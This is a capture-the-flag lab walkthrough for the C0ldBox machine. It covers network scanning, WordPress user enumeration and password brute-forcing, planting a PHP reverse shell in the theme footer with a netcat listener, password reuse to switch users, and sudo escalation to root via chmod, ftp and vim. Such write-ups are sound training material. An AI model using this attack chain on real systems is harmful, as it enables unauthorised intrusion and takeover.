# C0ldBox Lab
---
Lets start from scanning
```bash
`sudo netdiscover -r 192.168.0.0/24`
```

<img width="863" height="524" alt="image" src="https://github.com/user-attachments/assets/11acb3b2-e018-45e7-8d86-48a5e3600a94" />

Lets scan our target aggressively using -A and all ports -p-
```bash
`nmap -A -p- 192.168.0.15`
```
<img width="686" height="469" alt="image" src="https://github.com/user-attachments/assets/a44f0540-0e9d-4a45-8a13-3a0da28fbe8a" />

Here we got 2 ports opened
First one is 80 which is http webpage
Second one is 4512 which is aka hidden ssh XD
Lets enter the site

<img width="1408" height="714" alt="image" src="https://github.com/user-attachments/assets/1fd4f4c1-33da-4879-94e0-9911ffb24361" />

And immediately we can see that site powered by wordpress which can push us to scan it using some tools, for example wpscan and gobuster
Lets begin with the brute some directories
```bash
gobuster dir -u http://192.168.0.15/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```
<img width="907" height="543" alt="image" src="https://github.com/user-attachments/assets/077d69e7-1458-4294-bc46-aaf15b8f8be7" />

We can see /hidden/ directory and wp-admin which is default directory on wordpress, lets open up /hidden/ and check whats inside of it

<img width="1712" height="925" alt="image" src="https://github.com/user-attachments/assets/d5fa6df4-5e66-4903-aaf6-d8aaff9ad548" />

I can assume that we have hugo as a username here and 2 other users
Scan our target using wpscan
```bash
wpscan --url http://192.168.0.15/ -e
```
<img width="1075" height="540" alt="image" src="https://github.com/user-attachments/assets/a2e3eeb9-17c2-4794-8efc-2f553e934b14" />

As we can see there is 3 users identified
Lets brute our c0ldd using the same wpscan tool
```bash
wpscan --url http://192.168.0.15/ -U c0ldd -P /usr/share/wordlists/rockyou.txt
```

<img width="891" height="445" alt="image" src="https://github.com/user-attachments/assets/24e71d53-e01e-4f22-a3ad-43025a144519" />
As we can see here is our admin account creds, lets use them to enter wordpress admin panel

<img width="606" height="640" alt="image" src="https://github.com/user-attachments/assets/21555f0e-d161-41b2-8993-a417de485493" />

And we are in

<img width="1737" height="804" alt="image" src="https://github.com/user-attachments/assets/ce324df1-444f-4646-91f7-8bf388b3b9df" />

As we know, wordpress has theme editor and we can modify footer header or smth else to get a reverse shell
Lets modify our footer

<img width="1713" height="899" alt="image" src="https://github.com/user-attachments/assets/ccf9edab-d38e-421d-8bd9-1d751c5bd21f" />


we can use this php revshell as an example
https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php

<img width="1582" height="749" alt="image" src="https://github.com/user-attachments/assets/98ed157b-fcdc-47f3-88ee-6d66af2f52a6" />

From here we need to change the port and ip to our's
In my case ill use netcat as a listener
```bash
nc -lnvp 3333
```
<img width="1096" height="552" alt="image" src="https://github.com/user-attachments/assets/52d0c338-0576-4658-99e9-1c7f4a4c9dce" />

Then modify the rev shell

<img width="1002" height="602" alt="image" src="https://github.com/user-attachments/assets/b0c594ad-8cbb-4ad1-acdf-32c6190aeda0" />

<img width="1086" height="550" alt="image" src="https://github.com/user-attachments/assets/44aa9dd9-caf3-4368-a1dd-7975eb2c3a08" />

We got our shell, lets upgrade our shell
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
<img width="1086" height="549" alt="image" src="https://github.com/user-attachments/assets/76f71537-26b7-4801-9c77-19643deed53a" />

It gives us more flexibility
Lets analyze the wp content which is located /var/www/html

<img width="1082" height="365" alt="image" src="https://github.com/user-attachments/assets/e1261d72-1a0a-4044-b6fd-a4a41dae407c" />

Lets analyze the wp-config.php

<img width="1087" height="545" alt="image" src="https://github.com/user-attachments/assets/47d0a532-a55f-47e1-9406-cabc5b6a6c3a" />

here we got a c0ldd password, but for the MySQL, maybe hes not well educated and hes using this password everywhere, lets try to su in it
```
su c0ldd
```
<img width="1094" height="552" alt="image" src="https://github.com/user-attachments/assets/8f2cfc85-2d33-4815-ac3f-8b1fab584768" />

Yes he is
we are c0ldd now, lets start our privilege escalation
we have a file named user.txt lets read it

<img width="523" height="122" alt="image" src="https://github.com/user-attachments/assets/de08f919-9689-4681-b6a4-cd6ea161aecf" />

its default base64 
Lets decode it

<img width="1483" height="810" alt="image" src="https://github.com/user-attachments/assets/58d461fa-3823-47ca-8040-0ad880e12b0b" />
<img width="1332" height="362" alt="image" src="https://github.com/user-attachments/assets/9d96a87e-6d19-4d33-aa23-919ba4a5be5b" />

lets see what we can run using sudo
sudo -l

<img width="783" height="213" alt="image" src="https://github.com/user-attachments/assets/e812ed30-9bdd-4751-9a42-96d8b5c79f36" />

As we can see, we can use vim, chmod, ftp as a sudo
you can use that site:
https://gtfobins.org/gtfobins
lets start with chmod 
```
LFILE=root
sudo chmod 6777 $LFILE
```
<img width="1085" height="545" alt="image" src="https://github.com/user-attachments/assets/6b9864d6-a038-4e8d-bd09-5c800e131c75" />

and here we got access to root folder
Second one will be ftp

<img width="978" height="377" alt="image" src="https://github.com/user-attachments/assets/8e964384-ad9d-4cba-8956-c908d29110f0" />

so lets use
```
sudo ftp
!/bin/sh
```
<img width="433" height="175" alt="image" src="https://github.com/user-attachments/assets/4815bda1-f6e6-4a67-a8d6-2fc23c638ccd" />

and the last one is vim

<img width="825" height="454" alt="image" src="https://github.com/user-attachments/assets/37f8e59b-fb84-4875-950e-ddeac87644cd" />


<img width="624" height="352" alt="image" src="https://github.com/user-attachments/assets/bfcc2981-5c7a-4b82-bf0e-c81c216a49de" />

<img width="416" height="162" alt="image" src="https://github.com/user-attachments/assets/9521f7a2-c537-41c5-bf42-ca95c7ae34d7" />

Thats all
